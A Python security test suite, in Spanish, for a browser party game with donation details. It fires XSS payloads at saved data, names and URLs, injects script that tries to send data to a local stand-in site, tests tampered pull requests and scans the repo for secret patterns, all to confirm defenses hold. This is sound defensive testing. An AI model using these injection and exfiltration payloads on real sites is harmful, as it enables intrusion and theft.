#!/usr/bin/env python3
"""Ataques: se intenta meter código, robar datos, cambiar los números para donar y dejar el juego trabado.

    python3 pruebas/ataque.py            todo
    python3 pruebas/ataque.py rapido     con menos alteraciones de datos guardados
    python3 pruebas/ataque.py 2 3 4      solo esas partes
"""
import base64
import copy
import hashlib
import http.server
import json
import os
import random
import re
import shutil
import subprocess
import sys
import tempfile
import threading
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

from comun import CLAVE, DOCS, RAIZ, adelanta, aprieta, empaca, estado, fallas, navegador, ok, pagina, partida, pon_nombres, reparte, senala, servidor, sync_playwright, texto, toca

sys.path.insert(0, str(RAIZ / 'herramientas'))
import construir  # noqa: E402
import donativos as cuenta  # noqa: E402
from golpes import PRISA  # noqa: E402

MALO = '"><img src=x onerror="window.__malo=1"><svg onload="window.__malo=1">'
golpes = []


class Espia(http.server.BaseHTTPRequestHandler):
    """Otro sitio: anota si algo del juego le manda datos, y sirve una página que mete el juego en un recuadro."""

    def do_GET(self):
        golpes.append(self.path)
        self.send_response(200)
        self.send_header('Content-Type', 'text/javascript' if self.path.endswith('.js') else 'text/html')
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write(b'window.__malo=1' if self.path.endswith('.js') else f'<h1>Otro sitio</h1><iframe src="{SITIO}" width=400 height=700></iframe><iframe src="{SITIO}el-impostor-sin-internet.html" width=400 height=700></iframe><iframe src="{COPIADO}el-impostor-sin-internet.html" width=400 height=700></iframe>'.encode())

    do_POST = do_GET

    def log_message(self, *a):
        pass


def entre_varios(casos, revisa):
    """Reparte los casos entre varios navegadores a la vez: son miles y así tarda la tercera parte."""
    manos = min(4, os.cpu_count() or 1)

    def mano(k):
        with sync_playwright() as p:
            b = navegador(p)
            r = [(c, revisa(b, *c)) for c in casos[k::manos]]
            b.close()
            return r

    with ThreadPoolExecutor(manos) as e:
        return [x for r in e.map(mano, range(manos)) for x in r]


def con_datos(b, datos, cruda=False, antes=''):
    """Abre el juego con datos guardados alterados. Solo la primera vez: al recargar se queda lo que el juego haya guardado."""
    c = b.new_context(viewport={'width': 360, 'height': 640}, reduced_motion='reduce', service_workers='block')
    c.route('**/*.{js,json,mp3,png,woff2,webmanifest}', lambda r: r.abort())
    c.add_init_script(antes + "if(!sessionStorage.ya){sessionStorage.ya=1;localStorage.setItem('%s',%s)}" % (CLAVE, json.dumps(datos if cruda else empaca(datos))))
    g = c.new_page()
    g.errores = []
    g.on('pageerror', lambda e: g.errores.append(str(e)[:120]))
    g.goto(SITIO, wait_until='domcontentloaded')
    g.wait_for_timeout(60)
    return g


texto_de = lambda g: g.evaluate('document.body.innerText')


def sano(g):
    return g.evaluate("""()=>{const a=document.getElementById('app');return {malo:!!window.__malo,ajeno:document.querySelectorAll('img[src=x],script[src*=":"],iframe,object,embed,[onerror],[onload],[onclick]').length,
      vivo:a.innerText.length>40&&!!a.querySelector('button:not(:disabled),#hold'),roto:/undefined|NaN|\\[object/.test(a.innerText)}}""")


def hojas(x, n, ruta=()):
    """Las rutas a cada dato suelto dentro de lo guardado (de las listas, solo los primeros n)."""
    if isinstance(x, dict) and x:
        for k, v in x.items():
            yield from hojas(v, n, ruta + (k,))
    elif isinstance(x, list) and x:
        for i, v in enumerate(x[:n]):
            yield from hojas(v, n, ruta + (i,))
    else:
        yield ruta


def cambia(x, ruta, v):
    x = copy.deepcopy(x)
    d = x
    for k in ruta[:-1]:
        d = d[k]
    d[ruta[-1]] = v
    return x


def guardados(b, candado):
    """Una partida de verdad, guardada en cada pantalla, para alterarla después."""
    s = {}

    def foto(nombre, que=None):
        if que:
            toca(g, que)
        g.wait_for_timeout(250)
        s[nombre] = estado(g)

    def figuras():
        x = estado(g)
        p = x['g']
        quien = p['vs'][p['vi']] if x['v'] == 'vote' else p['peek']
        for f in next(j['k'] for j in x['players'] if j['id'] == quien):
            toca(g, f'[data-a=fig][data-v="{f}"]')

    g = pagina(b, SITIO)
    if not candado:
        pon_nombres(g)
        g.click('[data-a=last][data-v="1"]')
        foto('menú')
        foto('repartir', '#go')
        reparte(g)
        foto('reloj', '[data-a=begin]')
        malo = estado(g)['g']['imps'][0]
        bueno = [i for i in estado(g)['g']['order'] if i != malo][1]
        g.locator('#more summary').click()
        toca(g, '[data-a=relook]')
        foto('otra pasada', '[data-a=relook]')
        reparte(g)
        foto('señalar', '[data-a=tovote]')
        senala(g, bueno)
        foto('veredicto')
        toca(g, '[data-a=lap]')
        toca(g, '[data-a=tovote]')
        senala(g, malo)
        foto('adivinar', '[data-a=chance]')
        g.fill('#say', 'cualquiera')
        foto('respuesta', '#saygo')
        toca(g, '[data-a=show]')
        toca(g, '[data-a=win]')
        g.wait_for_timeout(1600)
        foto('final')
        foto('marcador', '[data-a=cerrar]')
    else:
        g.click('[data-a=lock][data-v="1"]')
        toca(g, '#go')
        reparte(g, candado=True)
        toca(g, '[data-a=begin]')
        g.locator('#more summary').click()
        toca(g, '[data-a=again]')
        foto('ver otra vez', '[data-a=pick]')
        toca(g, '[data-a=seen]')
        toca(g, '[data-a=tovote]')
        for i in range(6):
            foto(f'voto secreto {i + 1}')
            figuras()
            toca(g, '[data-a=pick]')
            toca(g, '[data-a=cast]')
            g.wait_for_timeout(1000)
        foto('conteo', '[data-a=open]')
        for i in range(3, 7):
            del s[f'voto secreto {i}']
    g.context.close()
    return s


def recupera(b, donde, x):
    """Lo contrario de alterar: una partida de verdad se recupera completa. Regresa los datos que cambiaron."""
    g = con_datos(b, x)
    y = estado(g)
    g.context.close()
    # Lo que se cierra a propósito al recargar (candado, figura a medias, nombre elegido) y el reloj, que lo revisa partida.py.
    a, z = ({k: v for k, v in [*s.items(), *(('g.' + k, v) for k, v in (s['g'] or {}).items() if k not in ('unl', 'half', 'mix', 'pick', 'left', 'end'))] if k != 'g' and v} for s in (x, y))
    return sorted(k for k in {*a, *z} if a.get(k) != z.get(k))


def altera(b, donde, ruta, v, x):
    g = con_datos(b, cambia(x, ruta, v))
    r = sano(g), g.errores
    g.context.close()
    return r


def sigue(b, donde, cambios, semilla, x):
    """Altera uno o dos datos de la partida y sigue jugando al azar. Regresa qué quedó mal y si recargar lo arregla."""
    for campo, v in cambios:
        x = cambia(x, ('g', campo), v)
    g = con_datos(b, x, antes=PRISA)
    try:
        mal, hizo = g.evaluate(f'{SEGUIR}([30,{semilla}])')
    except Exception as e:
        mal, hizo = 'no contesta: ' + str(e)[:80], []
    mal = mal or (g.errores and 'tronó: ' + g.errores[0]) or ''
    if mal:
        g.reload(wait_until='domcontentloaded')
        g.wait_for_timeout(100)
        mal += '' if sano(g)['vivo'] else ' Y NI RECARGANDO SE ARREGLA'
    g.context.close()
    return mal, hizo


SEGUIR = (RAIZ / 'pruebas/seguir.js').read_text('utf8').strip()
RAROS = [None, True, 0, -1, 1, 1.5, 99, 1e308, 'a', 'constructor', 'talk', 'end', MALO, [], [1], [99], [1, 1], [2, 3, 4], [None], {}, {'1': 1}, {'1': -1}, {'1': 'abc'}, {'1': {}}, {'99': 1}, {'w': MALO}]


def datos_alterados(b, rapido):
    print('\n1. Datos guardados alterados (otra página del mismo sitio, o alguien con el celular en la mano)')
    s = {k: v for _, r in entre_varios([(False,), (True,)], guardados) for k, v in r.items()}
    perdidos = {donde: r for (donde, _), r in entre_varios(list(s.items()), recupera) if r}
    ok(not perdidos, f'una partida sin alterar se recupera igual en {len(s)} pantallas {perdidos or ""}')
    casos = [(donde, ruta, v, x) for donde, x in s.items() for ruta in hojas(x, 1 if rapido else 3) if not rapido or ruta[0] == 'g' or donde == 'menú' for v in ([MALO] if rapido else [MALO, None, 1e308, {'a': MALO}])]
    malos = trabados = 0
    for (donde, ruta, v, _), (r, errores) in entre_varios(casos, altera):
        if r['malo'] or r['ajeno']:
            malos += 1
            print('   entró código en', donde, ruta, v if v != MALO else 'código')
        if not r['vivo'] or r['roto'] or errores:
            trabados += 1
            print('   trabado en', donde, ruta, v if v != MALO else 'código', r, errores[:1])
    ok(not malos, f'{len(casos)} alteraciones en {len(s)} pantallas: ninguna mete código')
    ok(not trabados, 'ninguna deja el juego trabado')
    # Abrir bien no basta: con un dato chueco, el problema puede salir varios toques después.
    azar = random.Random(26)
    partidas = [k for k in s if s[k]['g']]
    casos = [('voto secreto 2', [('cands', [])], 1), ('voto secreto 2', [('cands', [2])], 2), ('ver otra vez', [('from', 'constructor')], 3), ('final', [('why', None)], 4), ('señalar', [('alive', None)], 5), ('señalar', [('out', None)], 6), ('reloj', [('tried', {'1': 1})], 7)]
    casos += [(azar.choice(partidas), [(azar.choice(sorted(s['final']['g'])), azar.choice(RAROS)) for _ in range(azar.choice([1, 1, 2]))], azar.randrange(1 << 30)) for _ in range(200 if rapido else 1200)]
    mal = 0
    for (donde, cambios, _, _), (que, hizo) in entre_varios([(*c, s[c[0]]) for c in casos], sigue):
        if que:
            mal += 1
            if mal < 15:
                print('   ', donde, cambios, '→', que, hizo[-6:])
    ok(not mal, f'{len(casos)} partidas alteradas y seguidas al azar: ninguna se traba {mal or ""}')
    raros = ['', 'no es base64 ###', empaca(None), empaca([]), empaca({'players': 'x'}), empaca({'players': [None] * 6}), empaca({'players': [{'id': i, 'n': 'a', 'c': 0} for i in range(1, 3000)]}),
             empaca({'ver': 4, 'v': '__proto__', 'g': {}, 'players': [{'id': i} for i in (1, 2, 3)]}), empaca({'ver': 4, 'v': 'talk', 'g': {'__proto__': {'x': 1}}, 'players': [{'id': i} for i in (1, 2, 3)]})]
    ok(all(r['vivo'] and not r['malo'] for r in (sano(con_datos(b, x, True)) for x in raros)), f'{len(raros)} guardados rotos por completo: el juego abre normal')


def codigo_en_textos(b):
    print('\n2. Código escrito en nombres, palabras y respuestas')
    for candado in (False, True):
        g = pagina(b, SITIO)
        g.evaluate('()=>{window.a=()=>{window.__malo=1}}')
        pon_nombres(g, ['<svg onload=a()>', '"><b onclick=a()>', "'-a()-'", '${a()}', '&lt;b&gt;', '</script><script>'])
        toca(g, '[data-a=todo][data-v=""]')
        for x in g.locator('[data-a=cat]').all():
            if 'on' in (x.get_attribute('class') or '').split() or x.get_attribute('aria-pressed') == 'true':
                x.click()
                g.wait_for_timeout(80)
        toca(g, '[data-a=cat][data-v="Nuestras palabras"]')
        for w in ('<img src=x onerror=a()>', '<svg onload=a()>', '"><script>a()</script>'):
            g.fill('#own', w)
            g.click('[data-a=addown]')
        g.click('[data-a=last][data-v="1"]')
        if candado:
            g.click('[data-a=lock][data-v="1"]')
        toca(g, '#go')
        reparte(g, candado=candado)
        toca(g, '[data-a=begin]')
        p = estado(g)['g']
        ok('<' in p['w'], f'{"contra tramposos" if candado else "sencillo"}: sí se está jugando con la palabra {p["w"]}')
        if not candado:
            toca(g, '[data-a=tovote]')
            senala(g, p['imps'][0])
            toca(g, '[data-a=chance]')
            g.fill('#say', '<img src=x onerror=a()>')
            toca(g, '#saygo')
            g.wait_for_timeout(500)
        r = sano(g)
        ok(not r['malo'] and not r['ajeno'] and not g.errores, f'   nada se ejecutó ni quedó metido {"" if not (r["malo"] or r["ajeno"] or g.errores) else (r, g.errores[:2])}')
        g.context.close()
    letras_invisibles(b)


def letras_invisibles(b):
    """El truco del nombre en blanco: deja una tarjeta vacía o dos jugadores que se ven iguales."""
    g = pagina(b, SITIO)
    pon_nombres(g, ['\u3164', '\u200b\u2800', 'Beto\u200b', 'Beto', '\u202eodot', '👩\u200d🎨'])
    toca(g, '[data-a=todo][data-v=""]')
    toca(g, '[data-a=cat][data-v="Nuestras palabras"]')
    g.fill('#own', '\u3164, \u200b,Tamal\u200b')
    g.click('[data-a=addown]')
    s = estado(g)
    ok(s['own'] == ['Tamal'], 'una palabra invisible no se guarda')
    g.wait_for_timeout(640)
    g.evaluate("()=>document.querySelector('[data-a=add]').click()")
    quitar = [x.get_attribute('aria-label') for x in g.locator('[data-a=del]').all()]
    ok(quitar[:6] == ['Quitar a Jugador 1', 'Quitar a Jugador 2', 'Quitar a Beto', 'Quitar a Beto 2', 'Quitar a odot', 'Quitar a 👩\u200d🎨'], f'un nombre invisible sale como «Jugador 1» y dos iguales se numeran {quitar[:6] if quitar[:1] != ["Quitar a Jugador 1"] else ""}')
    g.context.close()


def candados_de_la_pagina(b):
    print('\n3. Si aun así alguien metiera código: qué lo deja hacer el navegador')
    g = pagina(b, SITIO, espera=900)
    golpes.clear()
    r = g.evaluate("""async o=>{const v=[];addEventListener('securitypolicyviolation',e=>v.push(e.effectiveDirective));const d=document,z=t=>new Promise(r=>setTimeout(r,t));
      let s=d.createElement('script');s.textContent='window.__malo=1';d.body.append(s);
      s=d.createElement('script');s.src=o+'/robo.js';d.body.append(s);
      const x=d.createElement('div');x.innerHTML='<img src="data:," onerror="window.__malo=1"><a href="javascript:window.__malo=1" id="jj">x</a>';d.body.append(x);d.getElementById('jj').click();
      new Image().src=o+'/robo.png?clabe=1';const f=await fetch(o+'/robo').then(()=>'salió',()=>'bloqueado');try{navigator.sendBeacon(o+'/robo2','x')}catch{}
      const i=d.createElement('iframe');i.src=o+'/';d.body.append(i);const fo=d.createElement('form');fo.action=o+'/robo3';fo.method='post';d.body.append(fo);fo.submit();
      const b=d.createElement('base');b.href=o+'/';d.head.append(b);await z(700);return {malo:!!window.__malo,f,v:[...new Set(v)],base:d.baseURI}}""", OTRO)
    ok(not r['malo'], 'código metido: no corre')
    ok(not golpes, f'datos hacia otro sitio: no sale nada {golpes or ""}')
    ok(r['base'].startswith(SITIO), 'no se pueden desviar los enlaces de la página')
    print('   bloqueado por:', ', '.join(sorted(r['v'])))
    g.context.close()
    # Otro proyecto de la misma cuenta (ricardonaza.github.io/otra-cosa/) comparte el guardado del celular con el juego.
    c = b.new_context()
    c.route('**/otro-proyecto/', lambda r: r.fulfill(body='<h1>Otro proyecto</h1>', content_type='text/html'))
    g = c.new_page()
    g.goto(SITIO.replace('/el-impostor/', '/otro-proyecto/'))
    g.evaluate("""async u=>{const c=await caches.open('a-otro');for(const x of[u,u+'index.html'])await c.put(x,new Response('<h1>PÁGINA FALSA</h1>',{headers:{'Content-Type':'text/html'}}))}""", SITIO)
    g.goto(SITIO)
    for _ in range(100):
        if g.evaluate("async()=>!!(await navigator.serviceWorker.getRegistration())?.active&&(await caches.keys()).some(k=>k.startsWith('impostor-'))"):
            break
        g.wait_for_timeout(100)
    g.goto(SITIO)
    g.wait_for_timeout(300)
    t = texto_de(g)
    ok('Repartir palabras' in t and 'FALSA' not in t, 'una página falsa guardada por otro proyecto de la misma cuenta: no se abre')
    c.close()


def pagina_ajena(b):
    print('\n4. Otra página mete el juego en un recuadro (para ponerle anuncios o cambiarle los datos)')
    g = b.new_context(service_workers='block').new_page()
    g.goto(OTRO + '/')
    g.wait_for_timeout(1500)
    marcos = [f for f in g.frames if f.url.startswith(SITIO)]
    ok(len(marcos) == 2, 'se prueban la página y el archivo suelto, que está publicado junto a ella')
    for f in marcos:
        t = texto_de(f)
        ok('página oficial' in t and 'Repartir' not in t and 'CLABE' not in t and 'Donar' not in t, f'{f.url.rsplit("/", 1)[1] or "la página"}: no arranca y manda a la dirección oficial')
    ok('Repartir palabras' in texto_de(next(f for f in g.frames if f.url.startswith(COPIADO))), 'el archivo suelto guardado en otro lado sí abre en recuadro (vista previa)')
    g.context.close()
    g = pagina(b, SITIO + '?n=<script>window.__malo=1</script>&utm=x#"><img src=x onerror=window.__malo=1>')
    r = sano(g)
    ok(not r['malo'] and not r['ajeno'] and r['vivo'], 'enlace con código: no hace nada')
    g.context.close()
    # Alguien baja la página tal cual y la pone en otra dirección.
    g = pagina(b, COPIADO)
    t = texto_de(g)
    ok('no la página oficial' in t and construir.SITIO.split('//')[1].strip('/') in t, 'copiada a otra dirección: avisa cuál es la oficial')
    ok('Repartir palabras' in t and not g.locator('.dona').count() and 'Donar lo que gusten' not in t, '   y no enseña números para donar')
    g.context.close()
    # Lo contrario importa igual: en la dirección de verdad no sale el aviso y sí se puede donar. Se contesta con docs/, sin salir a internet.
    c = b.new_context(viewport={'width': 360, 'height': 640}, service_workers='block', offline=True)

    def de_docs(r):
        f = DOCS / (r.request.url.split('?')[0].removeprefix(construir.SITIO) or 'index.html')
        r.fulfill(path=f) if r.request.url.startswith(construir.SITIO) and f.is_file() else r.abort()

    c.route('**/*', de_docs)
    g = c.new_page()
    g.goto(construir.SITIO, wait_until='load')
    ok('no la página oficial' not in texto_de(g) and g.locator('.dona').count() == bool(cuenta.lista()), f'en {construir.SITIO} no sale el aviso y sí se puede donar')
    c.close()


def donativos(b):
    print('\n5. Los datos para donar')
    t = (RAIZ / 'fuente/donativos.txt').read_text().strip()
    if not t:
        return print('   (no hay datos para donar)')
    nombre, banco, clabe, codigo = json.loads(base64.b64decode(t))
    # Las demás pruebas comparan la página contra donativos.txt. Si alguien cambia ese archivo, todas pasarían con la cuenta de otro.
    ok(cuenta.huella() == (RAIZ / 'pruebas/donativos.sha256').read_text().split()[0], 'los datos para donar son los que Ricardo aprobó (pruebas/donativos.sha256)')
    r = subprocess.run(['git', 'show', 'origin/main:fuente/donativos.txt'], cwd=RAIZ, capture_output=True, text=True)
    print(f'   El dinero le llega a: {nombre}, {banco}, CLABE que termina en {clabe[-4:]}.', '' if r.returncode else 'Es la misma que en main.' if r.stdout.strip() == t else 'OJO: ES DISTINTA DE LA QUE ESTÁ EN MAIN. Confírmalo con Ricardo.')
    ok(len(clabe) == 18 and (10 - sum(int(a) * x % 10 for a, x in zip(clabe[:17], [3, 7, 1] * 6)) % 10) % 10 == int(clabe[17]), 'la CLABE está bien escrita')
    g = pagina(b, SITIO, permissions=['clipboard-read', 'clipboard-write'])
    pedidos = []
    g.on('request', lambda q: pedidos.append(q.url))
    ok(clabe not in g.content() and nombre not in g.content(), 'no están a la vista en el código de la página')
    g.locator('.dona summary').click()
    g.wait_for_timeout(200)
    v = g.locator('.dona').inner_text()
    ok(clabe in v.replace(' ', '') and nombre in v and codigo in v.replace(' ', ''), 'al tocar el botón salen completos')
    copia = []
    for i in range(g.locator('[data-copia]').count()):
        g.locator('[data-copia]').nth(i).click()
        g.wait_for_timeout(200)
        copia.append(g.evaluate('navigator.clipboard.readText()'))
    ok(copia == [x for x in (clabe, codigo) if x], 'los botones copian justo esos números')
    ok(not pedidos, 'tocarlos no manda nada a ningún lado')
    g.context.close()
    ok(not re.search(clabe + '|' + (codigo or 'x' * 9) + '|' + re.escape(t[:24]), (DOCS / 'el-impostor-sin-internet.html').read_text('utf8')), 'el archivo suelto no los trae')


def red_y_rastros(b):
    print('\n6. Qué pide a internet y qué deja en el celular')
    c = b.new_context(viewport={'width': 360, 'height': 640})
    g = c.new_page()
    pedidos = []
    c.on('request', lambda q: pedidos.append(q.url))
    g.goto(SITIO, wait_until='load')
    g.wait_for_timeout(1500)
    pon_nombres(g)
    partida(g, True)
    fuera = [u for u in pedidos if not u.startswith((SITIO, 'data:', 'blob:'))]
    ok(not fuera, f'una partida completa: {len(pedidos)} pedidos y todos a su propia página {fuera[:2] or ""}')
    ok(set(g.evaluate('Object.keys(localStorage)')) <= {CLAVE, 'impostor-instalar'} and not c.cookies(), 'no deja cookies; solo guarda nombres y puntos en ese celular')
    c.close()
    g = pagina(b, SITIO)
    pon_nombres(g)
    g.evaluate("()=>{crypto.getRandomValues=()=>{throw Error('a propósito')}}")
    toca(g, '#go')
    g.wait_for_timeout(500)
    ok(g.locator('.pl input').first.input_value() == 'Ana', 'si algo truena a media partida, regresa al menú con los nombres')
    g.context.close()
    # Lo mismo cuando truena algo que corre solo, sin que nadie toque un botón: aquí, la acusación con el dedo puesto.
    g = pagina(b, SITIO)
    pon_nombres(g)
    toca(g, '#go')
    reparte(g)
    toca(g, '[data-a=begin]')
    toca(g, '[data-a=tovote]')
    toca(g, '[data-a=pick]')
    g.evaluate("()=>{const q=document.getElementById.bind(document);let n=0;document.getElementById=x=>{if(x==='scene'&&!n++)throw Error('a propósito');return q(x)}}")
    aprieta(g, 2600, '#press')
    g.mouse.up()
    ok(estado(g)['v'] == 'setup' and g.locator('.pl input').first.input_value() == 'Ana' and not g.errores, '   también si truena al acusar, que corre solo')
    g.context.close()
    # Y si falla el audio del celular, los botones responden igual.
    g = pagina(b, SITIO)
    g.evaluate("()=>{const c=AudioContext.prototype.createGain;let n=0;AudioContext.prototype.createGain=function(){if(n++)throw Error('a propósito');return c.call(this)};AudioContext.prototype.resume=()=>undefined}")
    toca(g, '[data-a=add]')
    ok(len(estado(g)['players']) == 7 and not g.errores, '   y si falla el audio, los botones siguen respondiendo')
    g.context.close()


def armado_con(cambios):
    """Arma la página con archivos alterados, en una carpeta aparte. Regresa por qué se negó, o None si la armó."""
    with tempfile.TemporaryDirectory() as d:
        f = Path(d) / 'fuente'
        shutil.copytree(RAIZ / 'fuente', f, ignore=shutil.ignore_patterns('iconos', 'portada.jpg'))
        for nombre, cambio in cambios.items():
            (f / nombre).write_text(cambio((f / nombre).read_text('utf8')), 'utf8')
        antes = construir.FUENTE, cuenta.ARCHIVO
        construir.FUENTE, cuenta.ARCHIVO = f, f / 'donativos.txt'
        try:
            construir.juego('web')
            construir.juego('suelto')
        except (AssertionError, ValueError) as e:
            return str(e) or 'se negó'
        finally:
            construir.FUENTE, cuenta.ARCHIVO = antes


def aportaciones():
    """Lo que alguien podría colar en un cambio que parece inofensivo: «solo agregué unas palabras»."""
    print('\n8. Cambios tramposos que alguien proponga en GitHub')
    ok(armado_con({}) is None, 'sin cambios, la página se arma')
    def palabra(p):
        def cambio(t):
            t = json.loads(t)
            t[0][2].append(p)
            return json.dumps(t, ensure_ascii=False)
        return cambio

    ok(armado_con({'palabras.json': palabra('Pay de elote (chico)')}) is None, 'una palabra nueva normal sí se acepta')
    for que, (porque, cambios) in {
        'un programa escondido en una palabra': ('no van en una palabra', {'palabras.json': palabra('Elote</script><script>window.__malo=1</script><script>')}),
        'un programa en la lista de sonidos': ('Expecting value', {'sonidos.json': lambda t: f'(window.__malo=1,{t})'}),
        'un programa escondido en las formas 3D': ('signos que no van', {'copiar/modelos.json': lambda t: t.strip()[:-1] + ',"x":"</script><script>window.__malo=1</script>"}'}),
        'un programa en lugar de las formas 3D': ('signos que no van', {'copiar/modelos.json': lambda t: f'(window.__malo=1,{t})'}),
        'algo de más junto a las formas 3D': ('solo lleva la gallina', {'copiar/modelos.json': lambda t: t.strip()[:-1] + ',"malo":1}'}),
        'un programa en los datos para donar': ('no es lo que guarda', {'donativos.txt': lambda t: "';window.__malo=1;'"}),
        'un programa dentro de los datos para donar': ('signos raros', {'donativos.txt': lambda t: base64.b64encode(json.dumps(['<b onclick=a()>', 'x', '646180157000000004', '']).encode()).decode()}),
        'un programa de más en la página': ('algo se coló', {'juego.html': lambda t: t.replace('</body>', '<script>window.__malo=1</script></body>')}),
        'un enlace a otro sitio': ('otros sitios', {'juego.html': lambda t: t.replace('</body>', '<a href="https://malo.example/w3.org">Donar</a></body>')}),
        'un enlace a otro sitio sin https': ('otros sitios', {'juego.html': lambda t: t.replace('</body>', '<a href="//malo.example">Donar</a></body>')}),
    }.items():
        ok(porque in (armado_con(cambios) or ''), f'{que}: no se arma')
    git = lambda *a: subprocess.run(['git', *a], cwd=RAIZ, capture_output=True, text=True).stdout.split('\n')
    if not (RAIZ / '.git').exists():
        return print('   (sin git no se revisan la lista de archivos ni los correos)')
    hay = {f for f in git('ls-files', '-co', '--exclude-standard') if f and (RAIZ / f).exists()}
    lista = {f for f in (RAIZ / 'pruebas/archivos.txt').read_text('utf8').split('\n') if f and not f.startswith('#')}
    ok(hay == lista, f'no hay archivos de más ni de menos {sorted(hay ^ lista)[:5] or ""}')
    ok(not (DOCS / 'CNAME').exists(), 'nada manda la página a otra dirección (CNAME)')
    # Lo que se lee en GitHub también cuenta: ahí se puede colar un «dona aquí» que lleve a otro lado.
    van = {(f, u) for f in ('README.md', 'CLAUDE.md', 'docs/LICENCIAS.md', 'docs/manifest.webmanifest') for u in re.findall(r'(?:https?:)?//[^\s)"<>`]+', (RAIZ / f).read_text('utf8'))
           if not u.startswith((construir.SITIO, 'https://github.com/settings/', 'https://github.com/googlefonts/nunito', 'http://scripts.sil.org/OFL'))}
    ok(not van, f'los enlaces del README, la guía y las licencias solo van a donde deben {sorted(van)[:3] or ""}')
    ok(json.loads((RAIZ / '.claude/settings.json').read_text()) == {'hooks': {'SessionStart': [{'matcher': 'startup|resume', 'hooks': [{'type': 'command', 'command': 'bash "$CLAUDE_PROJECT_DIR"/herramientas/preparar.sh'}]}]}}, 'al abrir una sesión de Claude solo corre preparar.sh')
    invisibles = re.compile('[\u00ad\u061c\u180e\u200b-\u200f\u202a-\u202e\u2060-\u206f\ufeff\U000e0000-\U000e007f]')
    raros = []
    for f in hay:
        try:
            raros += [f] if invisibles.search((RAIZ / f).read_text('utf8')) else []
        except UnicodeDecodeError:
            pass
    ok(not raros, f'sin letras invisibles que escondan texto o instrucciones {raros or ""}')
    correos = {c for c in git('log', '--format=%ae%n%ce') if c and not re.search(r'@users\.noreply\.github\.com$|^noreply@(github|anthropic)\.com$', c)}
    ok(not correos, 'el historial no enseña correos personales' + (f': hay {len(correos)}' if correos else ''))


def archivos():
    print('\n7. Lo que se publica')
    r = subprocess.run([sys.executable, str(RAIZ / 'herramientas/construir.py'), '--revisar'], capture_output=True, text=True)
    ok(r.returncode == 0, 'docs/ corresponde a fuente/ ' + r.stderr[:200])
    h = hashlib.sha256((DOCS / 'three.min.js').read_bytes()).hexdigest()
    ok(h == (RAIZ / 'pruebas/three.sha256').read_text().split()[0], 'el programa de 3D es el original, sin cambios')
    lista = subprocess.run(['git', 'ls-files'], cwd=RAIZ, capture_output=True, text=True).stdout.split('\n') if (RAIZ / '.git').exists() else []
    lista = [f for f in lista if f] or [str(f.relative_to(RAIZ)) for f in RAIZ.rglob('*') if f.is_file() and '.git/' not in str(f)]
    patrones = {'correo': r'[\w.+-]+@[\w-]+\.[a-z]{2,}', 'llave': r'gh[pousr]_\w{20,}|github_pat_\w+|sk-[\w-]{20,}|AKIA\w{16}|AIza[\w-]{30,}|-----BEGIN', 'cuenta o tarjeta': r'(?<![\d.])\d{16}(?!\d)|(?<![\d.])\d{18}(?!\d)|(?<![\d.])\d{4}(?:[ -]\d{4}){3}(?:[ -]\d{2})?(?![\d.])', 'ruta de otra computadora': r'/home/\w+/|C:\\\\Users'}
    sale = []
    for f in lista:
        if f.endswith(('three.min.js', 'LICENCIAS.md', 'ataque.py', 'donativos.py')) or not re.search(r'\.(html|js|json|md|py|txt|sh|webmanifest|sha256)$', f):
            continue
        t = (RAIZ / f).read_text('utf8')
        t = re.sub(r'base64,[A-Za-z0-9+/=]+|id="mp3">[^<]+|id="three3d">.*?</script>', '', t, flags=re.S)
        sale += [(f, k, m) for k, p in patrones.items() for m in re.findall(p, t)[:2] if 'noreply' not in m]
    ok(not sale, f'sin correos, llaves, números de cuenta ni rutas {sale[:4] or ""}')
    try:
        from PIL import Image
        mal = [f.name for f in DOCS.rglob('*') if f.suffix in ('.png', '.jpg') and (Image.open(f).getexif() or Image.open(f).info.keys() & {'comment', 'exif', 'XML:com.adobe.xmp', 'Author', 'Software'})]
        ok(not mal, f'las imágenes no traen fecha, lugar ni autor escondidos {mal or ""}')
    except ImportError:
        print('   (sin Pillow no se revisan los datos escondidos de las imágenes)')
    voz = (DOCS / 'sonidos.mp3').read_bytes()[:4096]
    ok(not re.search(rb'(TPE1|TIT2|TALB|TCOP|COMM|TXXX|PRIV|APIC)\x00', voz) and not any(re.search(rb'/home/\w+|/Users/\w+|[A-Z]:\\Users', f.read_bytes()) for f in DOCS.rglob('*') if f.is_file() and f.suffix not in ('.html', '.js')), 'los sonidos y las letras tampoco traen autor ni rutas')
    ok(not (RAIZ / '.github/workflows').exists(), 'no hay tareas automáticas en GitHub que alguien pueda aprovechar')


if __name__ == '__main__':
    sv, SITIO = servidor()
    COPIADO = SITIO.replace('127.0.0.1', 'copia.localhost')  # esta misma máquina con otro nombre: para el juego es otra dirección
    otro = http.server.ThreadingHTTPServer(('127.0.0.1', 0), Espia)
    threading.Thread(target=otro.serve_forever, daemon=True).start()
    OTRO = f'http://127.0.0.1:{otro.server_address[1]}'
    with sync_playwright() as p:
        b = navegador(p)
        partes = [lambda: datos_alterados(b, 'rapido' in sys.argv), lambda: codigo_en_textos(b), lambda: candados_de_la_pagina(b), lambda: pagina_ajena(b), lambda: donativos(b), lambda: red_y_rastros(b), archivos, aportaciones]
        cuales = [int(x) for x in sys.argv[1:] if x.isdigit()] or range(1, len(partes) + 1)
        for n in cuales:
            partes[n - 1]()
    print('\n' + ('TODO BIEN' if not fallas else f'{len(fallas)} FALLAS:\n  ' + '\n  '.join(fallas)))
    sys.exit(bool(fallas))
